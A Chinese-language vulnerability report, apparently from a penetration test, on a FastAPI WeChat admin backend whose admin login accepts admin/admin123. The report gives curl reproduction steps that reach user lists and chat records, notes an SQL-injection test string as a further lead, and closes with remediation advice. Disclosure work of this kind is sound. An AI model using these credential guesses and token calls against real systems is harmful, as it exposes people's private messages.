# weChat-master API（FastAPI）后台弱凭据 admin/admin123 → 管理员会话与用户/聊天数据泄露

## 一句话

9001 端口 `weChat-master API` 的后台登录接口 `/admin-api/auth/login` 使用弱凭据 **admin / admin123** 即可登录，返回管理员 token；携 `Authorization: Bearer <token>` 可读后台配置、用户清单、好友与聊天记录明细。同服务 `/docs` 与 `/openapi.json` 零鉴权暴露全部 44 个端点，根路径主动提示默认账号 `demo / demo`。

## 前置条件

- 目标高位端口（本例 9001）可从外网直连，`server: uvicorn`。
- 零账号即可开始；只需要一次弱凭据验证（≤50 次/入口）。
- 直连 `curl -s --noproxy '*'`；走代理易被改写。

## 复现步骤

### 0) 指纹与服务自报

```bash
B=http://<target>:9001
curl -s "$B/"
# 200 {"ok":true,"service":"weChat-master API","docs":"/docs","hint":"默认账号 demo / 密码 demo"}
curl -s "$B/openapi.json" | head -c 300
# 200 {"openapi":"3.1.0","info":{"title":"weChat-master API","version":"1.0.0"}...}
# 统计 path 数：44；其中含 /admin-api/auth/login、/admin-api/configs、/admin-api/app-users
```

`/docs`（Swagger UI）同样零鉴权可打开，等于免费拿到完整接口地图。

### 1) 弱凭据验证（一次命中，非字典）

```bash
curl -s -X POST "$B/admin-api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin123"}'
# 200 {"code":200,"msg":"登录成功","message":"登录成功",
#      "data":{"token":"9ca9b4cc5b35d0266eb3b07c1b9b4502a5258e1998c1a9c4","username":"admin"}}
```

实测尝试序列（共 6 发）：`admin/admin`、`admin/123456`、`root/root`、`test/test`、`admin/password` 均 `401 账号或密码错误`；`admin/admin123` 第 5 发命中。

### 2) 用 token 读后台配置（判据：返回后端接口契约）

```bash
TK=9ca9b4cc5b35d0266eb3b07c1b9b4502a5258e1998c1a9c4
curl -s "$B/admin-api/configs" -H "authorization: Bearer $TK"
# 200 {"code":200,"msg":"ok","data":[
#   {"id":2,"name":"通讯录分组","apiPath":"/wechatUser/findWechatFriendPage","method":"GET","enabled":true},
#   {"id":1,"name":"会话列表","apiPath":"/wechatUser/findWechatRecordPage", ...}]}
```

### 3) 读用户清单与业务数据（数据泄露证据）

```bash
curl -s "$B/admin-api/app-users?page=1&pageSize=5" -H "authorization: Bearer $TK"
# 200 {"code":200,"data":{"total":1,"list":[{"id":1,"username":"demo",
#      "wcName":"authtest7005'||(SELECT 666)||'x","wcNum":"demo_wx_001","wcAddress":"广东 深圳"}]}}

curl -s "$B/admin-api/app-users/1/overview" -H "authorization: Bearer $TK"
# {"friendCount":8,"momentCount":18,"recordCount":4,"chatMessageCount":39}

curl -s "$B/admin-api/app-users/1/wechat-records" -H "authorization: Bearer $TK"
# 200 返回 id / wcName / recordTime / wcContent 记录明细
```

`wcName` 里保留 `authtest7005'||(SELECT 666)||'x` 这类历史测试串，佐证输入侧曾未清洗（可作下一步注入面线索）。

### 4) 前台默认账号（同服务的第二入口）

```bash
curl -s -X POST "$B/wechatUser/login?userName=demo&userPsd=demo"
# 200 {"code":0,"msg":"登录成功","data":{"id":1,"msg":"<会话票据>","wcName":"...","wcNum":"demo_wx_001"}}
```

### 5) 前端指向确认（如何找到这个后端）

```bash
curl -s http://<target>:8088/ | grep -oE '/assets/index-[A-Za-z0-9_-]+\.js'
curl -s http://<target>:8088/assets/index-BQJhcJr5.js | grep -o 'http://<target>:9001'
# 主包硬编码后端地址，且路由含 /admin-api/auth/login
```

## 判据

**成立**需同时满足：
1. `/admin-api/auth/login` 用弱凭据返回 `code:200` 与 `data.token`（不是仅 200 空壳）；
2. 该 token 以 `Authorization: Bearer <token>` 可读至少一个管理接口的真实业务数据（`/admin-api/configs` 或 `/admin-api/app-users`）；
3. 阴性对照：错误口令返回 `code:401 账号或密码错误`，排除"登录接口无校验"。

## 影响边界（如实）

- 可直接读取：后台接口配置（含 apiPath/responseJson）、用户清单（用户名/昵称/微信号/地区）、好友与聊天记录明细、活动统计。
- 未验证：服务器系统权限、数据库直连、内网横向；本条只坐实"后台会话 + 业务数据读取"。
- 定 high：管理员会话可直接读业务数据面，但未取得服务器/数据库权限。

## 失败时的常见原因

1. **端口/协议错**：这是 uvicorn 明文 HTTP；用 https 会 TLS 失败。
2. **路径前缀错**：后台登录是 `/admin-api/auth/login`，不是 `/api/auth/login`。
3. **token 用法错**：必须 `Authorization: Bearer <token>`，缺 Bearer 或放 query 均 401。
4. **弱口令被改**：若 admin/admin123 回 401，先读根路径 `hint` 与 `/openapi.json` 找默认账号提示，再按 ≤50 次/入口做少量常见组合验证，切勿字典轰炸。
5. **只打了 8088 前端**：8088 是 ElementAdmin 静态站，真实 API 在 9001；从前端主包 grep 后端地址。
6. **走了代理**：响应可能被改写；必须 `--noproxy '*'`。

## 修复建议

删除默认账号与弱口令、强制首次登录改密、后台登录加频控与 MFA、关闭 `/docs` 与 `/openapi.json` 的匿名访问、对 `admin-api` 前缀统一加鉴权中间件。